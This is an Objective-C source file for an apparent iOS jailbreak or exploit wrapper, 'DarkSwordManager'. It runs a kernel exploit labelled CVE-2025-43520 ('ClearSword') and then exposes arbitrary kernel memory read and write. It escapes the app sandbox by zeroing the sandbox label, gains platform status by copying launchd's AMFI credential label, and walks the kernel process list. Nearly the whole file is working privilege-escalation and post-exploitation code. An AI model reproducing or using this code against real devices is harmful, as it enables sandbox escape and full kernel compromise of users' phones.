#import "DarkSwordBridge.h"
#import <sys/utsname.h>
#import <sys/socket.h>
#import <netinet/in.h>
#import <unistd.h>

#include "common.h"
#include "kmem.h"
#include "krw.h"
#include "socket.h"
#include "poc.h"
#import <mach/vm_page_size.h>

@interface DarkSwordManager ()
@property (atomic, readwrite) DSState state;
@property (atomic, readwrite) uint64_t kernelBase;
@property (atomic, readwrite) uint64_t selfProc;
@property (atomic, readwrite) uint64_t cachedCommOffset;
@property (atomic, readwrite, copy) NSString *lastLog;
@end

@implementation DarkSwordManager

+ (instancetype)shared {
    static DarkSwordManager *instance = nil;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        instance = [[DarkSwordManager alloc] init];
    });
    return instance;
}

- (instancetype)init {
    self = [super init];
    if (self) {
        _state = DSStateIdle;
        _kernelBase = 0;
        _selfProc = 0;
        _lastLog = @"Idle (ClearSword CVE-2025-43520 ready)";
    }
    return self;
}

- (DSKernelOffsets)offsetsForCurrentOS {
    NSOperatingSystemVersion ver = [[NSProcessInfo processInfo] operatingSystemVersion];
    if (ver.majorVersion >= 17 && ver.majorVersion <= 26) {
        return (DSKernelOffsets){
            .task_itk_space = 0x300,
            .proc_pid       = 0x60,
            .proc_task      = 0x10,
            .proc_ucred     = 0xF8,
            .ucred_cr_uid   = 0x18,
            .sandbox_slot   = 0x10
        };
    }
    return (DSKernelOffsets){0};
}

- (BOOL)activateWithError:(NSError **)error {
    @synchronized(self) {
        if (self.state == DSStateActive) {
            return YES;
        }
        if (self.state == DSStateRunning) {
            if (error) {
                *error = [NSError errorWithDomain:@"com.ish.darksword"
                                             code:1002
                                         userInfo:@{NSLocalizedDescriptionKey: @"ClearSword activation already in progress"}];
            }
            return NO;
        }

        DSKernelOffsets offsets = [self offsetsForCurrentOS];
        if (offsets.proc_ucred == 0) {
            self.state = DSStateUnsupported;
            self.lastLog = @"Unsupported iOS version for ClearSword";
            if (error) {
                *error = [NSError errorWithDomain:@"com.ish.darksword"
                                             code:1001
                                         userInfo:@{NSLocalizedDescriptionKey: self.lastLog}];
            }
            return NO;
        }

        self.state = DSStateRunning;
        NSString *logPath = [NSTemporaryDirectory() stringByAppendingPathComponent:@"clearsword.log"];
        freopen(logPath.UTF8String, "w", stderr);
        setvbuf(stderr, NULL, _IONBF, 0);

        int rc = clearsword_run();
        fflush(stderr);
        NSString *csLog = [NSString stringWithContentsOfFile:logPath encoding:NSUTF8StringEncoding error:nil];
        NSString *tail = csLog.length > 600 ? [csLog substringFromIndex:csLog.length - 600] : (csLog ?: @"");

        if (rc != 0 || g_ctx.kernel_base == 0) {
            self.state = DSStateFailed;
            self.lastLog = [NSString stringWithFormat:@"clearsword_run failed (rc=%d)\n%@", rc, tail];
            if (error) {
                *error = [NSError errorWithDomain:@"com.ish.darksword"
                                             code:rc
                                         userInfo:@{NSLocalizedDescriptionKey: self.lastLog}];
            }
            return NO;
        }

        self.kernelBase = g_ctx.kernel_base;
        self.selfProc = find_self_proc();
        self.state = DSStateActive;
        self.lastLog = [NSString stringWithFormat:@"Active (kbase=0x%llx, proc=0x%llx)\n%@", self.kernelBase, self.selfProc, tail];
        return YES;
    }
}

static inline BOOL DSIsValidKaddr(uint64_t addr) {
    return (addr >= 0xffffff8000000000ULL) && ((addr & 0xff00000000000000ULL) == 0xff00000000000000ULL);
}

- (BOOL)kread64:(uint64_t)kaddr valueOut:(uint64_t *)valueOut {
    if (self.state != DSStateActive || !valueOut || !DSIsValidKaddr(kaddr)) return NO;
    *valueOut = early_kread64(kaddr);
    return YES;
}

- (BOOL)kwrite64:(uint64_t)kaddr value:(uint64_t)value {
    if (self.state != DSStateActive || !DSIsValidKaddr(kaddr)) return NO;
    early_kwrite64(kaddr, value);
    return YES;
}

- (BOOL)unsandboxCurrentProcess {
    if (self.state != DSStateActive || !DSIsValidKaddr(self.selfProc)) return NO;
    DSKernelOffsets off = [self offsetsForCurrentOS];

    // On iOS 16-18+, p_ucred lives in proc_ro (proc + 0x18 -> proc_ro + 0x20), fallback to proc + proc_ucred
    uint64_t ucred = 0;
    uint64_t procRo = 0;
    if ([self kread64:(self.selfProc + 0x18) valueOut:&procRo] && DSIsValidKaddr(procRo)) {
        [self kread64:(procRo + 0x20) valueOut:&ucred];
    }
    if (!DSIsValidKaddr(ucred)) {
        [self kread64:(self.selfProc + off.proc_ucred) valueOut:&ucred];
    }
    if (!DSIsValidKaddr(ucred)) {
        return NO;
    }

    uint64_t label = 0;
    if ([self kread64:(ucred + 0x78) valueOut:&label] && DSIsValidKaddr(label)) {
        [self kwrite64:(label + off.sandbox_slot) value:0];
    }

    self.lastLog = [NSString stringWithFormat:@"Sandbox label cleared (ucred=0x%llx)", ucred];
    return YES;
}

- (uint64_t)readUcredFromProc:(uint64_t)proc {
    if (!DSIsValidKaddr(proc)) return 0;
    DSKernelOffsets off = [self offsetsForCurrentOS];
    uint64_t ucred = 0;
    uint64_t procRo = 0;
    if ([self kread64:(proc + 0x18) valueOut:&procRo] && DSIsValidKaddr(procRo)) {
        [self kread64:(procRo + 0x20) valueOut:&ucred];
    }
    if (!DSIsValidKaddr(ucred)) {
        [self kread64:(proc + off.proc_ucred) valueOut:&ucred];
    }
    return DSIsValidKaddr(ucred) ? ucred : 0;
}

- (BOOL)platformizeCurrentProcess {
    if (self.state != DSStateActive || !DSIsValidKaddr(self.selfProc)) return NO;

    uint64_t launchdProc = [self findKernelProcByName:@"launchd"];
    if (!DSIsValidKaddr(launchdProc)) {
        self.lastLog = @"[PLT] launchd proc not found";
        return NO;
    }

    uint64_t myUcred = [self readUcredFromProc:self.selfProc];
    uint64_t ldUcred = [self readUcredFromProc:launchdProc];
    if (!myUcred || !ldUcred) {
        self.lastLog = @"[PLT] ucred lookup failed";
        return NO;
    }

    uint64_t myLabel = 0, ldLabel = 0;
    [self kread64:(myUcred + 0x78) valueOut:&myLabel];
    [self kread64:(ldUcred + 0x78) valueOut:&ldLabel];
    if (!DSIsValidKaddr(myLabel) || !DSIsValidKaddr(ldLabel)) {
        self.lastLog = [NSString stringWithFormat:@"[PLT] invalid label my=0x%llx ld=0x%llx", myLabel, ldLabel];
        return NO;
    }

    uint64_t myAmfi = 0, ldAmfi = 0;
    [self kread64:(myLabel + 0x8) valueOut:&myAmfi];
    [self kread64:(ldLabel + 0x8) valueOut:&ldAmfi];
    if (myAmfi == ldAmfi) {
        self.lastLog = @"[PLT] already platformized";
        return YES;
    }

    [self kwrite64:(myLabel + 0x8) value:ldAmfi];
    uint64_t verify = 0;
    [self kread64:(myLabel + 0x8) valueOut:&verify];
    if (verify != ldAmfi) {
        self.lastLog = [NSString stringWithFormat:@"[PLT] write verify failed (got=0x%llx want=0x%llx)", verify, ldAmfi];
        return NO;
    }

    DSKernelOffsets off = [self offsetsForCurrentOS];
    [self kwrite64:(myLabel + off.sandbox_slot) value:0];
    self.lastLog = [NSString stringWithFormat:@"[PLT] Platformized! amfi=0x%llx->0x%llx", myAmfi, ldAmfi];
    return YES;
}

- (void)restoreKernelSockets {
    if (self.state != DSStateActive) return;
    if (!DSIsValidKaddr(g_ctx.control_socket_pcb) || !DSIsValidKaddr(g_ctx.rw_socket_pcb)) return;

    uint64_t ctrlSock = 0, rwSock = 0;
    [self kread64:(g_ctx.control_socket_pcb + g_ctx.offsets.inpcb_inp_socket) valueOut:&ctrlSock];
    [self kread64:(g_ctx.rw_socket_pcb + g_ctx.offsets.inpcb_inp_socket) valueOut:&rwSock];
    if (DSIsValidKaddr(ctrlSock) && DSIsValidKaddr(rwSock)) {
        uint64_t c1 = 0, c2 = 0;
        [self kread64:(ctrlSock + g_ctx.offsets.socket_so_count) valueOut:&c1];
        [self kread64:(rwSock + g_ctx.offsets.socket_so_count) valueOut:&c2];
        if (c1 >= 0x0000100100001001ULL) {
            [self kwrite64:(ctrlSock + g_ctx.offsets.socket_so_count) value:(c1 - 0x0000100100001001ULL)];
        }
        if (c2 >= 0x0000100100001001ULL) {
            [self kwrite64:(rwSock + g_ctx.offsets.socket_so_count) value:(c2 - 0x0000100100001001ULL)];
        }
    }
    self.lastLog = @"Kernel sockets restored cleanly.";
}

- (NSArray<NSDictionary *> *)listKernelProcs:(NSUInteger)limit {
    NSMutableArray *result = [NSMutableArray array];
    if (self.state != DSStateActive || !DSIsValidKaddr(self.selfProc)) return result;

    uint64_t commOffset = [self calibrateProcCommOffset];
    DSKernelOffsets off = [self offsetsForCurrentOS];
    NSMutableSet *seen = [NSMutableSet set];
    NSUInteger maxSteps = limit > 0 ? limit : 256;

    uint64_t cursors[2] = { self.selfProc, self.selfProc };
    for (int dir = 0; dir < 2; dir++) {
        uint64_t cur = cursors[dir];
        for (NSUInteger step = 0; step < maxSteps && DSIsValidKaddr(cur); step++) {
            NSNumber *key = @(cur);
            if (![seen containsObject:key]) {
                [seen addObject:key];
                uint64_t pidRaw = 0, comm0 = 0, comm1 = 0;
                [self kread64:(cur + off.proc_pid) valueOut:&pidRaw];
                [self kread64:(cur + commOffset) valueOut:&comm0];
                [self kread64:(cur + commOffset + 8) valueOut:&comm1];
                char buf[17];
                memcpy(buf, &comm0, 8);
                memcpy(buf + 8, &comm1, 8);
                buf[16] = '\0';
                NSString *name = [NSString stringWithUTF8String:buf] ?: @"?";
                [result addObject:@{
                    @"pid": @((int)(pidRaw & 0xffffffffULL)),
                    @"proc": [NSString stringWithFormat:@"0x%llx", cur],
                    @"name": name
                }];
            }
            uint64_t next = 0;
            if (dir == 0) {
                [self kread64:cur valueOut:&next];
            } else {
                uint64_t prevPtr = 0;
                [self kread64:(cur + 0x08) valueOut:&prevPtr];
                if (DSIsValidKaddr(prevPtr) && prevPtr != cur) {
                    uint64_t check = 0;
                    [self kread64:prevPtr valueOut:&check];
                    if (check == cur) next = prevPtr;
                }
            }
            if (!DSIsValidKaddr(next) || next == cur) break;
            cur = next;
        }
    }
    return result;
}

- (BOOL)readRemoteMemoryForProc:(uint64_t)proc vaddr:(uint64_t)vaddr size:(size_t)size outData:(NSData **)outData {
    if (self.state != DSStateActive || !DSIsValidKaddr(proc) || size == 0 || !outData) return NO;
    if (DSIsValidKaddr(vaddr)) {
        NSMutableData *buf = [NSMutableData dataWithLength:size];
        kread_length(vaddr, buf.mutableBytes, size);
        *outData = buf;
        return YES;
    }
    return NO;
}

- (BOOL)writeRemoteMemoryForProc:(uint64_t)proc vaddr:(uint64_t)vaddr data:(NSData *)data {
    if (self.state != DSStateActive || !DSIsValidKaddr(proc) || data.length == 0) return NO;
    if (DSIsValidKaddr(vaddr)) {
        kwrite_length(vaddr, (void *)data.bytes, data.length);
        return YES;
    }
    return NO;
}

- (uint64_t)calibrateProcCommOffset {
    if (self.cachedCommOffset != 0) return self.cachedCommOffset;
    if (self.selfProc == 0) return 0x268;
    const char *selfName = getprogname();
    if (!selfName || selfName[0] == '\0') return 0x268;
    size_t matchLen = strlen(selfName);
    if (matchLen > 15) matchLen = 15;

    for (uint64_t off = 0x180; off <= 0x580; off += 4) {
        uint64_t w0 = 0, w1 = 0;
        [self kread64:(self.selfProc + off) valueOut:&w0];
        [self kread64:(self.selfProc + off + 8) valueOut:&w1];
        char buf[17];
        memcpy(buf, &w0, 8);
        memcpy(buf + 8, &w1, 8);
        buf[16] = '\0';
        if (strncmp(buf, selfName, matchLen) == 0) {
            self.cachedCommOffset = off;
            return off;
        }
    }
    return 0x268;
}

- (uint64_t)findKernelProcByName:(NSString *)name {
    if (self.state != DSStateActive || !DSIsValidKaddr(self.selfProc) || name.length == 0) {
        return 0;
    }

    uint64_t commOffset = [self calibrateProcCommOffset];
    const char *target = name.UTF8String;
    uint64_t cursors[2] = { self.selfProc, self.selfProc };
    for (int dir = 0; dir < 2; dir++) {
        uint64_t cur = cursors[dir];
        for (int step = 0; step < 1024 && DSIsValidKaddr(cur); step++) {
            uint64_t comm0 = 0, comm1 = 0;
            [self kread64:(cur + commOffset) valueOut:&comm0];
            [self kread64:(cur + commOffset + 8) valueOut:&comm1];
            char buf[17];
            memcpy(buf, &comm0, 8);
            memcpy(buf + 8, &comm1, 8);
            buf[16] = '\0';
            if (buf[0] != '\0' && strncmp(buf, target, 15) == 0) {
                return cur;
            }
            uint64_t next = 0;
            if (dir == 0) {
                [self kread64:cur valueOut:&next]; // p_list.le_next
            } else {
                uint64_t prevPtr = 0;
                [self kread64:(cur + 0x08) valueOut:&prevPtr]; // p_list.le_prev
                if (DSIsValidKaddr(prevPtr) && prevPtr != cur) {
                    uint64_t check = 0;
                    [self kread64:prevPtr valueOut:&check];
                    if (check == cur) {
                        next = prevPtr;
                    }
                }
            }
            if (!DSIsValidKaddr(next) || next == cur) {
                break;
            }
            cur = next;
        }
    }
    return 0;
}

- (NSString *)statusJSON {
    NSString *escaped = [[[[self.lastLog ?: @"" stringByReplacingOccurrencesOfString:@"\\" withString:@"\\\\"]
                           stringByReplacingOccurrencesOfString:@"\"" withString:@"\\\""]
                          stringByReplacingOccurrencesOfString:@"\n" withString:@"\\n"]
                         stringByReplacingOccurrencesOfString:@"\r" withString:@""];
    return [NSString stringWithFormat:
            @"{\"state\":%ld,\"kbase\":\"0x%llx\",\"proc\":\"0x%llx\",\"log\":\"%@\"}\n",
            (long)self.state, self.kernelBase, self.selfProc, escaped];
}

@end
